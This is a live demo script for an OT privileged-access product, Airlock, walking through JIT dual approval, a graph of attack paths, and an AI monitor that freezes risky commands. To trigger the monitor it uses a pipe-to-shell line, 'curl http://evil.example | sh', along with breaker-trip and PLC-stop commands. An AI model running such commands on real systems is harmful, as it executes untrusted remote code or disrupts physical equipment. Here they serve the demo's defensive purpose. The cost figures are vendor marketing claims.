# Eigenia Airlock v2.1.0 — Executive Board Preview (15-Minute Live Demo Script)

**Audience:** Executive Leadership, Board Risk Committee, Plant/Utility General Managers, CISO  
**Duration:** 15 Minutes (4 timed acts, zero slideware required)  
**Environment:** Single-VM 16 GB RAM Lab Stack (`docker/docker-compose.yml` + `docker/docker-compose.lab.yml`)  
**Console URL:** `http://localhost:4600` · **API:** `http://localhost:8600`

---

## Pre-Demo Readiness Check (T-5 Minutes)

Run once before stakeholders join to ensure the lab stack is healthy and reset to a clean baseline:

```bash
cd /Users/jim/One_PAM
docker compose -f docker/docker-compose.yml -f docker/docker-compose.lab.yml --env-file docker/.env ps
bash scripts/reset_demo_scenario.sh
curl -fsS http://127.0.0.1:8600/api/health
```

Open three browser tabs in advance:
1. **Tab 1 — Command Overview & Blast-Radius Graph:** `http://localhost:4600/graph`
2. **Tab 2 — 4-Eyes JIT Workflows & Approvals:** `http://localhost:4600/workflows`
3. **Tab 3 — Live Workspace & Sentinel Console:** `http://localhost:4600/workspace`

---

## Minute 0–3: Blast-Radius Graph & Choke-Point Isolation

**Narrative Anchor:** *"Today, a single compromised contractor VPN credential or shared jump-box password creates a lateral path straight to substation relays and plant control systems. Before we grant a single session, Airlock maps every reachable path and shows us where to cut the blast radius."*

### Live Actions
1. Navigate to **`/graph`** (`http://localhost:4600/graph`).
2. Highlight the four-tier topology materialized in PostgreSQL 18 + NetworkX (`GET /api/v1/graph/topology`):
   - **Principals (`usr:*`, `agt:*`):** Operators, contractors, and governed AI/MCP agents.
   - **Controls (`role:*`, `jit:*`):** RBAC roles and approval-gated JIT edges.
   - **Brokers (`gateway:*`, `account:*`):** Native `asyncssh` SSH/SFTP, `guacd` HTML5 RDP/VNC, RFC 2217 Serial, and vaulted credentials.
   - **Critical Assets (`ast:*`):** e.g., `ast:scada-hmi`, `ast:sel-rtac`, `ast:sel-451-relay`, `ast:pg-core`.
3. Point to the **Choke Points** panel (`compute_choke_points(top_k=5)` / `minimum_node_cut`), identifying the fewest nodes whose isolation severs standing access to high-criticality OT zones.
4. Run a **What-If Policy Simulation** (`POST /api/v1/graph/what-if`) or click **Convert to JIT** (`POST /api/v1/graph/convert-jit`) on a standing path to show real-time graph invalidation across workers via Redis Pub/Sub.

**Key Takeaway:** Zero standing privileges by construction—every path to critical OT assets becomes time-boxed, MFA-gated, and visually provable.

---

## Minute 3–7: Live 4-Eyes JIT Approval & Single-Use Zero-Standing Access

**Narrative Anchor:** *"Standing shared vendor passwords fail audits and create breach dwell time. Watch how a contractor requests emergency access to an OT asset and gets dual-authorized without anyone ever seeing a static password."*

### Live Actions
1. Switch to **`/workflows`** (`http://localhost:4600/workflows`).
2. Show the visual React Flow workflow **`wf-ot-4eyes`** (*OT-SCADA 4-Eyes + Break-Glass Auto-Rotate*, 30-minute TTL, `require_dual_approval: true`, `break_glass_auto_rotate: true`).
3. Submit a JIT elevation request (`POST /api/v1/jit/requests`) tied to a change ticket (e.g., `ticket_ref: "CHG-2026-0419"`):
   ```bash
   curl -fsS -X POST http://127.0.0.1:8600/api/v1/jit/requests \
     -H "Content-Type: application/json" \
     -d '{
       "requester": "marco",
       "asset_id": "ast:scada-hmi",
       "zone": "ot-scada",
       "workflow_id": "wf-ot-4eyes",
       "ticket_ref": "CHG-2026-0419",
       "reason": "Inspect feeder relay telemetry during planned maintenance"
     }'
   ```
4. Show the request entering **`pending`** state (`approvals_required: 2`) and dispatching a signed ChatOps webhook card (`#ot-security-soc`).
5. Apply **Approver 1** (`elena`) and **Approver 2** (`nadia`) via `POST /api/v1/jit/requests/{request_id}/decide`, noting that a single approver cannot self-satisfy 4-eyes control:
   - `elena` is a demo persona: it exists only on a stack started with `AIRLOCK_SEED_DEMO_USERS=true` (the default in `docker/docker-compose.yml`, never in production). See README "Default Accounts & First Run" for its password. With authentication enforced, each approver signs in and sends the decision as themselves; `approver` defaults to the signed-in user.
   - After Approver 1: status remains `pending` (`1/2` recorded).
   - After Approver 2: status transitions to **`approved`** with a strict 30-minute expiry (`expires_at`).
6. Issue a **Single-Use Token** (`POST /api/v1/single-use/issue` with `mode="connection_token"` or `mode="break_glass_rotate"`), or a 60-second **Vendor Share Link** (`POST /api/v1/single-use/shares`). Highlight that the token is consumed atomically (`POST /api/v1/single-use/consume`) and any second replay returns HTTP `410 Gone`.

**Key Takeaway:** Every vendor and engineer session requires dual human sign-off, valid change-ticket correlation (with safe OT break-glass logging if WAN/ITSM is down), and atomic single-use credentials.

---

## Minute 7–11: Sentinel OT Safe-Mode Soft-Exit Freeze

**Narrative Anchor:** *"Controls engineers refuse IT security tools that blindly kill SSH or serial links mid-firmware-flash and brick a substation RTAC. Watch how Eigenia Airlock's Active AI Sentinel stops an unsafe command while keeping the physical equipment link alive."*

### Live Actions
1. Switch to **`/workspace`** (`http://localhost:4600/workspace`) or open an interactive WebSocket terminal to an OT zone (`ws://localhost:8600/ws/terminal/demo-ot-1?zone=ot-scada&asset_id=ast:scada-hmi`).
2. Run a benign operational read command (e.g., `uptime` or `whoami`). Sentinel scores it **`OBSERVE`** (`risk_score < 40`) and executes normally.
3. Submit an obfuscated or high-risk OT command—for example, a base64-encoded payload or a direct breaker/PLC halt command (`dnp3_ctrl breaker_trip` in `electric_coop`, or `plc_stop` in `critical_manufacturing`, or `curl http://evil.example | sh`):
   - **First Escalation:** Tier-1A de-obfuscator (`evaluate_tier1a`) + Tier-1B `pgvector` HNSW MITRE match triggers **`DUAL_WARNING`** (`60s` grace countdown, notifying both technician and authorizer—**link stays up**).
   - **Second High-Risk Attempt:** `SessionGuardStateMachine` transitions to **`STEP_UP_FREEZE`**:
     - `input_locked: true` (unsafe command input is frozen at the airlock).
     - `allow_hard_kill: false` (the underlying OT transport is **not** dropped).
     - An incident card is spawned on the governance board (`/board`) and streamed to SIEM.
4. Show the authorizer recovery controls in **`/sentinel`** or via API:
   - Grant a one-time +60s safe grace extension: `POST /api/v1/sessions/{session_id}/pause-exit?extra_seconds=60`
   - Unlock after 4-eyes / TOTP verification: `POST /api/v1/sessions/{session_id}/unlock`
   - Explicit gated E-Stop (only when `confirm_ot_kill=true` + audit reason): `POST /api/v1/sessions/{session_id}/emergency-stop`

**Key Takeaway:** Zero OT bricking risk. Unsafe actions are frozen cleanly at the airlock without tearing down active engineering links.

---

## Minute 11–15: Signed NERC CIP / NIS2 Compliance Bundle & TCO Anchor

**Narrative Anchor:** *"Every click we just demonstrated is already hash-chained, replay-recorded, and ready for your next regulator audit—at a fraction of legacy enterprise PAM cost and infrastructure."*

### Live Actions
1. Verify the SHA-256 hash chain integrity across the entire ledger:
   ```bash
   curl -fsS http://127.0.0.1:8600/api/v1/audits/verify
   ```
   Point out `prev_hash -> event_hash` continuity (`0` breaks).
2. Export a 1-click HMAC-SHA256 signed regulatory bundle (`NIS2`, `NERC_CIP`, `IEC62443`, `AWIA_EPA`, `ISO27001`, or `SOC2`):
   ```bash
   curl -fsS "http://127.0.0.1:8600/api/v1/audits/export?framework=NERC_CIP" | head -n 40
   ```
   Show the mapped controls (`CIP-003-9 R2`, `CIP-005-7 R2`, `CIP-010-4 R1`, `CIP-015`), the `signature` field, and optional Ed25519 Merkle batch provenance (`POST /api/v1/audits/cdt-flush`).
3. **Executive TCO & Footprint Anchor:** Close with the operational simplicity comparison from Eigenia's 5-year PAM TCO benchmark (50 operators / 250 critical assets):
   - **Legacy Enterprise Suites:** Commercial 5-year TCO median is **$635,000** (up to **$1,460,000** for multi-tier Windows/MSSQL estates like CyberArk PAM requiring 1.0 FTE + multi-node vault/RDSH infrastructure + closed proprietary binaries).
   - **Eigenia Airlock v2.1.0:** Apache-2.0 open, inspectable control plane running on a **single Linux host (4 vCPU, 16 GB RAM)** via Docker Compose—or a **2-node Active-Passive HA pair (<30s RTO, zero Kubernetes)**—with zero GPLv3/AGPL/SSPL core dependencies (verified by CycloneDX 1.6 SBOM gate) and single-tenant data sovereignty.

---

## Suggested Close & Next Step

Propose the **30-Day Non-Intrusive DMZ/Lab Design-Partner Pilot** (`docs/design-partner/Pilot-Charter-and-Success-Criteria.md`):
- Deploy Airlock on one 16 GB RAM Linux VM in the OT IDMZ or lab VLAN.
- Activate one facility Sector Pack (`electric_coop`, `critical_manufacturing`, or `water_utility`).
- Onboard 3–5 representative assets (SSH/RTAC, HTML5 RDP HMI, Serial RTU, Read-Only Historian, HTTPS Portal) and execute the 10-scenario scorecard (`docs/lab-evaluation/Airlock-Lab-Evaluation-Guide.md`).
